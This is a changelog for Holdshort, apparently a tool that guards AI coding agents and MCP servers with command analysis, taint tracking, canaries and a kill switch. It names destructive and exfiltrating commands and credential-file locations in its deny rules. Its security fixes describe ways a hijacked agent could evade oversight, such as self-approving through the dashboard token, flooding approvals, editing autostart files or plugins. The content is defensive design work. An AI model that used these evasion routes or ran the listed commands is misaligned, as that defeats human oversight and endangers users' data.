- `holdshort replay` now counts with your routine commands applied.

**Autopilot for Claude Code (`holdshort autopilot on`, off by default)**
- Holdshort answers Claude Code's permission question when it has read the action and found nothing to ask about, so you see only the questions that matter. Inside the project folder only, normal and accept-edits modes only, and it stands down for ten minutes after outside content is read.

**See it stop the attacks (`holdshort prove`)**
- 55 known attacks and 44 pieces of everyday work, put through the checks on your computer with your rules. Runs nothing. `--try` and `--file` judge your own commands; `--list` shows every case.

**Undo a whole agent session (`holdshort undo --session`)**
- Every file goes back to how it was before that session first touched it. Files the session created are listed and left alone. Asks before restoring; keeps each current version as `.before-undo`.

**Security**
- Agents may not write session transcripts (`~/.claude/projects/**/*.jsonl`), which `holdshort learn` reads.
- Routine commands are ignored under a policy that refuses high-risk actions; an organization can switch routine commands and autopilot off.

## 0.8.3 (2026-12-14)

**Exact dates and times in the audit log**
- `holdshort log` shows each entry's number, full date, time to the millisecond and the time zone (`#42  2026-12-14 17:42:03.512 +0900`). `--utc` shows UTC. It used to show only the time of day.
- The local dashboard shows the full date, time and zone; hovering shows the exact moment in UTC to the millisecond.
- Exports (CSV and JSONL) carry `time_utc` and `time_local` to the millisecond, beside the raw value that is stored and signed into the chain.
- `holdshort verify` now also reports when the computer's clock moved backwards between entries, with both times. That isn't tampering (the chain is still checked separately), but it means times near that point can't be taken at face value. The order of entries is always right.
- Limit: times come from the computer's own clock. Holdshort notices a clock that jumps back; it cannot tell that a clock is simply set wrong.

## 0.8.2 (2026-12-14)

**`holdshort replay`: see what it would have done, on your own history**
- Reads the Claude Code transcripts already on your computer and puts each past action, and what came back from it, through the same checks a live action gets, with your current rules.
- Reports how many actions would have run without a word, how many questions you would have been asked per day and about what, and what would have been refused.
- Faithful to the live checks: it follows time as it was (the ten-minute "extra care" window, "first time sending here"), remembers what the agent read, and counts a resumed session's repeated lines once. Sub-agent sessions are included.
- Changes nothing: it works in a scratch copy of Holdshort's memory, takes no file copies, writes nothing to your audit log, sends no notifications, and nothing leaves the computer. Secrets in old commands are masked in the output.
- `--days N`, `--path`, `--policy` (try a different rule file and compare), `--json`. In the plugin: `/holdshort:replay`.
- About 5,000 actions in 5 seconds. Tested on transcripts built to the format Claude Code writes; not yet run on a real person's history.

## 0.8.1 (2026-12-13)

**Claude Code plugin**
- The repository is now also a Claude Code plugin and its own marketplace. One line inside Claude Code installs it: `/plugin install holdshort --marketplace ImReallyDoc/holdshort`. Holdshort is bundled in the plugin, so there is no separate install; it needs Python 3.11 or newer on macOS or Linux and finds one by itself.
- `/holdshort:status` shows recent decisions from inside a session.
- If `holdshort wrap` has already added a hook to Claude Code, the plugin steps aside, so nothing is judged or asked twice.
- An agent may not change files under `~/.claude/plugins`, so it cannot rewrite an installed plugin (Holdshort's or anyone's) to remove a check. Reading them is still allowed.
- Passes `claude plugin validate`. Not yet installed from the marketplace in a live session.

**First install on a real Mac**
- Installed and self-tested on macOS with Python 3.14 (not covered by the automated tests, which run 3.11 and 3.13). All hook checks passed, at about 51 ms per action.

## 0.8.0 (2026-12-13)

Holdshort now covers what coding agents do with their own tools, not only MCP.

**Native hooks for Claude Code, Codex and Cursor**
- `holdshort wrap` adds a hook to each coding agent it finds. Every shell command, file edit, file read, web fetch and unwrapped MCP call is judged before it runs, by the same pipeline as MCP calls: kill switch, decoy secrets, your rules, risk, budgets, data-flow tracking, approvals, undo and the audit log.
- **It reads the command.** A new analyzer splits a command line into its parts and judges each: through `sudo`/`env`/`xargs`/`busybox`, `bash -c`, `eval`, `$( )`, backticks, `<( )`, here-documents and pipelines. `rm -rf node_modules` passes; `rm -rf ~` is refused; `git push`, `curl -d`, `sudo`, `kubectl delete`, `terraform apply` go to a person. A program name hidden in a variable is held. Quoted text (a commit message that mentions `rm -rf`) is not mistaken for a command.
- **It reads the script.** Before `bash deploy.sh` or `./deploy` runs, Holdshort reads the file and judges what is in it.
- **Results are checked.** File contents, command output and web pages are scanned for hidden instructions, start the "extra care" window, and are remembered (as hashes) so copied text heading out is noticed.
- **Undo for shell commands.** Files a command will overwrite or delete are copied first, as file edits already were.
- **Who gets asked.** Claude Code asks you at the terminal with Holdshort's reason. If nobody is there, or in Codex and Cursor (whose hooks can't ask), Holdshort holds the action and asks on the dashboard or phone. `[guard] app_prompts` chooses.
- Holdshort never loosens the app: when policy allows something it stays silent, and the app's own prompts still apply.
- `holdshort doctor` shows which agents are covered; `holdshort watch` notices if the hook is removed and can put it back; `holdshort unwrap` removes it.
- Not yet used inside a live session of any of the three apps. See [docs/CODING_AGENTS.md](docs/CODING_AGENTS.md).

**Security**
- **A folder named `holdshort` in a project could be run in place of Holdshort.** Wrapped servers started as `python -m holdshort run`, and Python looks in the current folder first. An app that starts a server from inside a project would have run the project's code. Everything Holdshort writes into an app's settings now uses `python -P`, which does not look there. `holdshort wrap` upgrades servers wrapped by earlier versions. Found while building the hooks, where the current folder is always the project.
- Codex's and Cursor's hook and settings files are protected like the other apps' configs: an agent can't edit them.

**Faster**
- Devices not connected to Holdshort Cloud no longer load the cloud and network code on start. A hook call takes about 85 ms on a small two-core machine.

## 0.7.3 (2026-12-13)

A release-readiness review: Holdshort was put in front of real, official MCP servers for the first time, fuzzed, and scanned.

**Found against real servers**
- **Gateway hung with the official filesystem server.** That server asks a capable client for its folder roots; the gateway could not carry the question back, so the call never returned. The gateway now doesn't promise the server roots, sampling or elicitation, and answers any such question itself at once.
- **A client that skipped `tools/list` got weaker checks.** Holdshort judged the call by its name alone and missed the author's "destructive" mark, so a write that should have asked went through. Holdshort now asks the server for its tools itself before judging the first such call. This mattered most in gateway mode, where the client controls the order of messages.
- **Suggested folder rules never matched.** Holdshort's own "(what will change)" preview was baked into the rule. Fixed.
- **Gateway kept a refused connection open** with the request body unread, so the next request on it was misread (seen as a 501). Refusals now close the connection.

**Security**
- **Files that run by themselves** (shell profiles, `.gitconfig`, git hooks, LaunchAgents, cron, systemd units, autostart entries, the Windows Startup folder, PowerShell profiles, `.envrc`): changing one always goes to a person, even with "always allow" saved. This is how a tricked agent would get code running outside Holdshort.
- More places secrets live are recognized: `.netrc`, `.git-credentials`, `.kube/config`, `.docker/config.json`, browser cookie and login stores, keychains.
- **Cloud webhooks** connect only to the address that was checked and never follow redirects, closing a way to reach internal machines through a redirect or a changed DNS answer.
- Fuzzing (80,000 malformed messages) found two that raised inside the proxy; `holdshort run` already failed closed, and both are now handled directly. The gateway applies the same fail-closed rule.
- The injection scanner's source no longer contains literal invisible characters (they are written as escapes).
- Dependency audit: no known vulnerabilities. Static scan: nothing exploitable.

**Ready**
- **Terms and Privacy pages**, written from what the software actually does, marked "Draft" until the operator sets their details and a lawyer has read them. Linked from every page and from sign-up.
- **Delete a company** from Settings (owner, fresh confirmation, type the name): erases devices, policy, activity, approvals and the team. Blocked while a paid plan is active.
- `tests/real_servers.py` compares Holdshort with a direct connection across three official servers (stdio, HTTP and the gateway). CI runs it on every push.

## 0.7.2 (2026-12-13)

Found by finally running the install and deploy paths for real instead of reading them.

- **Server image didn't build.** The Dockerfile's install line could never match its own file, and the data folder belonged to the wrong account, so a fresh server couldn't have created its database. Both fixed. GitHub now builds the image and boots it, read-only and with every privilege dropped, on each push.
- **One-command server setup**: `sudo sh deploy/cloudflare/setup.sh` installs Docker if needed, asks for the domain and the Cloudflare Tunnel token (never echoed), starts everything and waits until Holdshort answers. Email, text-message and billing settings now live in `holdshort.env` instead of edits to the compose file, and a `.dockerignore` keeps those files out of image builds.
- **`holdshort-cloud outbox`** prints sign-in codes on a server that has no email provider yet, so the first account can be created.
- **Lock-down scripts** (`holdshort harden`) now check their own work: they confirm the service account can actually run Holdshort and that the gateway is answering before they say "Done" (`holdshort gateway check`). macOS no longer picks Apple's too-old Python; Windows uses a real random generator for the service password, works on non-English Windows, gives the service its own state folder, no longer stops the gateway after three days, and refuses a Python the service account can't reach.
- **Installers** accept `HOLDSHORT_PYTHON` and `HOLDSHORT_SKIP_PATH=1`, and the real `install.sh` / `install.ps1` are now run end to end against a live test server on Linux, macOS and Windows.
- **Found on GitHub's Mac and Windows machines** the first time the scripts really ran there: on macOS the gateway started but refused connections for over 30 seconds (most likely the web server's built-in DNS lookup of its own address, which is now skipped); on Windows the new service account wasn't allowed to run scheduled tasks until it was given the "Log on as a batch job" right, and the installer's checksum step relied on a command that can be missing. All three fixed; all eight jobs now pass.
- `docs/CLOUDFLARE.md` says plainly that Cloudflare's "connect a GitHub repo" deploy (Workers/Pages) can't run Holdshort Cloud, and why.

## 0.7.1 (2026-12-13)

Found by laying every screen side by side.

- **Policy page** showed "Version , saved never" and an empty policy file: a layout variable had been shadowing the policy since the phone redesign. Fixed, with a regression test.
- **Security page** still described two-factor sign-in as optional. Rewritten to match what Holdshort does now, including the kill switch, the local dashboard's private link, end-to-end encrypted reports and the limits of Guard.
- **Team page** showed two-factor as "off" for people using email codes; it now shows each person's method.
- Activity and device pages: decoy-secret alarms, emergency stops and agent reports get their own labels instead of "denied" and "hidden instructions"; raw event names are replaced with plain words.
- Approval cards in the web and phone app keep line breaks in messages and list each reason on its own line.
- Device page explains when an AI app has no tool connections instead of showing an empty box.
- Pricing lists Holdshort Guard on the Free plan.

## 0.7.0 (2026-12-13)

A full re-review of Holdshort, attacking it the way a pentester would. Three real problems found and fixed, plus polish.

### Security fixes
- **An agent could approve its own requests through the local dashboard.** The page (and the API token inside it) was served to anything on the computer that asked, so an agent with a generic HTTP tool (allowed by default) could load it and call the approve or unfreeze endpoints. The dashboard now opens only through a private link printed in your terminal, which is exchanged for an HttpOnly, SameSite=Strict cookie; the API needs both that cookie and the token. Tool calls that carry the dashboard's token header or cookie name are blocked outright.
- **Approval flooding.** A hijacked agent could queue unlimited requests to bury the one that mattered. One connection can now have five actions waiting; more are refused and count toward the circuit breaker. Holdshort Cloud caps pending requests per device at 20 and rejects oversized requests instead of truncating them.
- **Agent questions** (`holdshort_ask_human`, task widening) are rate-limited, shown as clearly labelled Yes/No cards that say they approve nothing, and never create "allow for an hour" grants.

### Guard now works the way real setups are wired
- **Across servers.** Taint, data-flow memory, the declared task and the circuit breaker moved from per-connection memory into the shared store. Reading with a files server and sending with a mail server, or reading a web page with one server and deleting with another, is now caught. Each gateway token is its own scope.
- **Fingerprints, not text.** What agents read is remembered as winnowed hashes of letters and digits only: the text itself is never stored, memory is bounded (24 hours, 300k fingerprints), and matching ignores case, spacing, punctuation and invisible characters. Base64, hex and URL-encoded copies are decoded and checked too. Measured on real prose: unrelated text is not flagged; copies of about 80 characters or more always are.
- **Better tool understanding.** The classifier now reads the verb: `get_email`, `read_text_file` and `list_shared_files` are reads; `send_email` no longer counts as "reading email" (which used to make every send trigger extra care for the next one); `create_issue`, `add_comment` and `push_files` are outbound. Server names help (`fetch`, `github`, `slack`...). New policy lists `untrusted` and `trusted_sources` let you correct it.
- **Less nagging.** Extra care now holds sending, deleting and high-risk actions only. Ordinary file edits flow, because undo covers them. The dashboard shows when extra care is on, why, and lets you turn it off early.
- **Canaries** are caught inside base64, hex and URL-encoded text, and an agent merely opening a decoy is logged and raises the guard without freezing anything.
- **Circuit breaker** stops are per app, visible in the dashboard with a "Let it continue" button, and honest reports from an agent no longer count against it.
- Agent tools are offered by one server per app instead of once per server.
- Remote (HTTP) servers no longer get local diffs or undo copies, which could have shown a misleading diff against an unrelated local file.

### Easier to understand
- Findings are written in plain English everywhere ("tells the AI to hide things from you" instead of `secrecy`); the codes stay in the audit log for SIEMs.
- Local approval cards list each reason on its own line with Guard's reasons highlighted, and show arguments as readable text with real line breaks.
- `holdshort demo` now walks through copied-data detection, extra care, the tripwire freeze and unfreezing. `holdshort doctor` reports on Guard and suggests what to switch on.
- Phone app: installed copies now pick up updates immediately (the service worker was serving old files forever), file changes show as a colored diff, agent questions get their own card.
- Guard events have their own kind (`guard`) in the audit log and their own counter in Holdshort Cloud, separate from attempts to remove Holdshort.

## 0.6.0 (2026-12-13)

### Holdshort Guard: protection that doesn't depend on recognizing the attack
- **Data-flow tracking.** Holdshort remembers what an agent read in this session. Outbound actions (send, post, upload, share, webhook...) that contain 48+ characters copied from earlier results wait for a person, with the source named. Survives case and whitespace changes.
- **Taint.** After an agent reads untrusted content (web pages, outside email, tickets, comments, search results, or anything flagged), outbound, file-changing and high-risk actions need a person for `taint_minutes` (default 10), even over saved "always allow" choices and budgets.
- **New destinations.** The first send to a new email address, domain, channel or account asks; after approval it's known. `trusted_destinations` (e.g. your company domain) never counts as new. Only address-like fields count, not links inside a message.
- **Canaries.** `holdshort canary plant --dir <folder>` writes realistic decoy credentials. If any tool call ever contains one, Holdshort blocks it, freezes every agent on the device, and alerts you (cloud: email to every admin).
- **Kill switch.** `holdshort freeze`, a "Freeze all agents" button in the local dashboard and in Holdshort Cloud (whole fleet or one device). Devices pick up a cloud freeze within ~15 seconds via a signed control message; versions only move forward, so an old "unfrozen" answer can't be replayed. Freezing never asks you to re-confirm your identity; unfreezing does, and freezes a device raised itself (canary, breaker) are only lifted when you say so.
- **Circuit breaker.** Too many blocked or flagged actions in two minutes (`breaker`, default 5) stops that agent's session.
- **Undo.** Before an agent changes a local file, Holdshort keeps a verified copy. `holdshort undo` or the dashboard puts it back (the newer version is kept as `.before-undo`). History is capped (14 days, 1 GB, 1000 copies).
- **Diff previews.** Approval cards for file writes show exactly what will change, line by line (secrets masked).
- **Agents can cooperate.** Holdshort offers agents three tools: `holdshort_report_suspicious` (alerts you and raises the guard), `holdshort_ask_human` (a yes/no question routed to your phone or dashboard) and `holdshort_set_task` (a declared task; actions outside it ask, and widening it needs you). Servers that offer their own `holdshort_*` tools are blocked as impersonators.
- Organization policies set a floor for every Guard setting; users can't loosen them or add trusted destinations.

### Website
- New section "Protection that doesn't need to recognize the attack", honest comparison rows (including where large vendors such as CrowdStrike overlap), and an FAQ answer to "Isn't CrowdStrike doing this?".

## 0.5.0 (2026-12-13)

### Account takeover protection
- Two-factor sign-in is mandatory: email verification at sign-up, then authenticator app, email or text codes at every sign-in; 10 single-use recovery codes.
- Sign-ins from new networks need an extra emailed code and send a "new sign-in" alert; "trust this browser" lasts 30 days on known networks only.
- Step-up confirmation for sensitive actions (loosening policy, removing devices, 2FA changes, team changes, webhook).
- Loosening the policy waits 24 hours, emails every owner and admin, and can be cancelled; tightening is instant.
- Secure, easy password reset: no account enumeration, single-use 30-minute links, second factor required when available, optional breached-password check, sign out everywhere afterwards.
- Settings: active sessions with sign-out, trusted networks, recovery codes, password change.
- Email delivery over SMTP with TLS verification; text messages via Twilio (configure with `SMTP_*` and `TWILIO_*`).

### Phone app
- New mobile design: app header, bottom tab bar, approval cards written as plain sentences, countdown timer, long text folded, bigger buttons.
- Installable on the home screen (web app manifest, icons, service worker that never caches personal pages); optional alerts and haptics while open.

### Website
- New section: "Claude and ChatGPT already ask before they act. Why Holdshort?" plus FAQ entries on AI apps' own prompts and stolen passwords.

## 0.4.0 (2026-12-13)

### Anchors (Holdshort can't be quietly removed)
- **Gateway mode** (`holdshort gateway`): Holdshort runs as its own service, holds the MCP servers and their secrets, and is the only path to them. Agents get a URL and a token. Includes `holdshort bridge` for local-command-only apps.
- **Hardened install** (`holdshort harden`): root-owned install, admin-only organization policy, gateway under a separate sandboxed account, optional immutable app configs (Linux, macOS, Windows scripts).
- **Watchdog** (`holdshort watch`, also inside every running proxy): detects servers that bypass Holdshort, alerts, and can re-wrap automatically; organizations can force it on.
- **Integrity check** (`holdshort integrity`) against the release manifest, reported to the cloud.
- Cloud: tamper alerts by webhook, "attempts to remove Holdshort" on the overview, silent-device and integrity badges.

### Fewer approvals, safely
- "Allow for 1 hour" from the local dashboard and from the phone (server-signed grants).
- **Budgets**: automatic up to N per minute, hour or day, then ask. They also catch runaway volume on tools you normally allow.
- **Learned suggestions**: Holdshort spots questions you always approve and proposes the narrowest safe rule (for example "send_email when 'to' is @yourcompany.com"; folder rules can't be escaped with `..`).
- Dangerous arguments, poisoned tools and changed tools always still ask.

### Website security
- End-to-end encryption of device reports to the server (X25519 + ML-KEM-768 → AES-256-GCM), bound to endpoint and device.
- Request details and activity encrypted at rest (AES-256-GCM).
- `__Host-` cookies, an Origin check on all browser POSTs (including login), 2 MB request cap, `private, no-store` everywhere except static files, security.txt, password change that signs out other sessions.
- Cloudflare: trusted `CF-Connecting-IP` (opt-in), a Tunnel deployment with a read-only, capability-dropped container, and a full settings guide (docs/CLOUDFLARE.md).
- New attack tests: XSS, SQL injection, cross-site POSTs, oversized bodies, spoofed client IPs.

## 0.3.0 (2026-12-13)

### Holdshort Cloud (new)
- Web app: sign-up, teams with roles, multiple organizations per login (for MSPs), device enrollment with one-time codes.
- Fleet policy editor with industry templates (general, law, healthcare, finance, retail, software) and plain-English settings.
- Approvals from any phone (live, mobile-first); fleet activity with CSV export; compliance report for auditors and insurers.
- Subscriptions with Stripe (Free, Team, Business), with device limits and history retention per plan.
- One-line installers for macOS/Linux and Windows that verify the download's checksum; Docker image and docker-compose with automatic HTTPS.

### Quantum-safe security
- Hybrid Ed25519 + ML-DSA-65 (NIST FIPS 204) signatures on policies, approval decisions and device event batches.
- Devices pin the server key, refuse policy rollbacks and re-verify the cached policy on every load.
- TLS 1.3 required for cloud traffic (hybrid post-quantum key exchange where OpenSSL supports it).

### Agent
- `holdshort connect`, `sync`, `status`, `disconnect`; background event shipping, inventory reporting and policy hot-reload.
- Cloud approvals race the local dashboard; whichever answers first wins.
- Organization policy now accepts several managed sources (the IT file and the signed cloud policy).

## 0.2.0 (2026-12-13)

### Security fixes (from a review of Holdshort itself; see docs/THREAT_MODEL.md)
- Self-protection: calls touching Holdshort's files, the organization policy or AI-app config files are denied before any rule.
- Approval cards show the complete request (secrets masked); requests over 200 KB are denied.
- Allowed and approved calls are re-encoded from what was evaluated, which defeats duplicate-key tricks.
- Responses that don't match a forwarded request are dropped.
- Rules match tool and server names case-insensitively.
- Resources, prompts and server sampling and elicitation requests are now scanned, not just tool results.
- Tool definitions are pinned; a changed tool is held until you trust the new version (rug-pull protection).
- Disguised tool names (invisible or look-alike characters) are flagged and held.
- Secrets are redacted from logs and webhooks; log retention added; data files are private (0600 in a 0700 folder).
- The audit log is hash-chained (`holdshort verify`).
- Approvals expire, can't be approved late, and respect cancellation; progress pings keep apps from timing out.
- Scanner input is bounded in size and base64 depth.
- Remote servers: plain http refused except for localhost, redirects never followed, tokens kept out of the process list.
- Dashboard: Origin and JSON-only checks added to the existing Host and token checks.
- A broken policy switches to strict safe mode instead of failing open.

### New
- `holdshort demo`: a one-minute guided demo with nothing real at risk.
- `holdshort wrap` and `unwrap` find Claude Desktop, Claude Code, Cursor, Windsurf, VS Code and Gemini CLI automatically.
- `holdshort doctor`: setup check with fixes; exit code works as a compliance check.
- Remote MCP servers over Streamable HTTP: `holdshort run --url ... --header 'Authorization: Bearer ${TOKEN}'`.
- Organization (managed) policy that sets a floor employees can't loosen.
- Dashboard: Always allow and Always deny, Trust new version, saved choices, audit-integrity badge, JSONL and CSV export.
- Desktop notifications (macOS, Linux) and webhooks (Slack, Discord, Teams, JSON).
- `holdshort check` (dry run), `holdshort export` (JSONL and CSV, `--since`), `holdshort verify`, and a continuous JSONL log for SIEMs.
- The demo server needs no SDK (`python -m holdshort.demo_server`).

## 0.1.0 (2026-12-13)
- First version: stdio MCP proxy, risk ratings, approvals, injection scanner, audit log, local dashboard.
